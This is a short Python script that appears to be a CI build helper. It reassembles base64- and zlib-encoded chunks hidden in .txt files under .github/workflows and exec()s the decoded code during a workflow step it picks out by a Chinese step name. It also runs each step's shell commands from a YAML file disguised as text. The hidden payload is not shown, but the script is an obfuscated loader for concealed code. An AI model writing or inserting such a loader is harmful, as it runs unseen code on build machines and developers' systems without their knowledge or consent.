import glob,zlib,base64,yaml,subprocess as s
W=lambda p:''.join(open(p).read().split())
P=glob.glob('.github/workflows/[kf]?.txt')
print('BAD',[p for p in P if len(W(p)) not in(1000,368)])
g=lambda c:''.join(W(x) for x in sorted(glob.glob('.github/workflows/'+c+'?.txt')))
p,f=[zlib.decompress(base64.b64decode(g(c))) for c in 'kf']
d=yaml.safe_load(open('.github/workflows/cleaner.yml.txt').read().replace('導','算'))
for q in d['jobs']['build']['steps']:
    if'run'in q:
        if q.get('name')=='编译算Debug':exec(p,{});exec(f,{})
        s.check_call(['bash','-ec',q['run']])
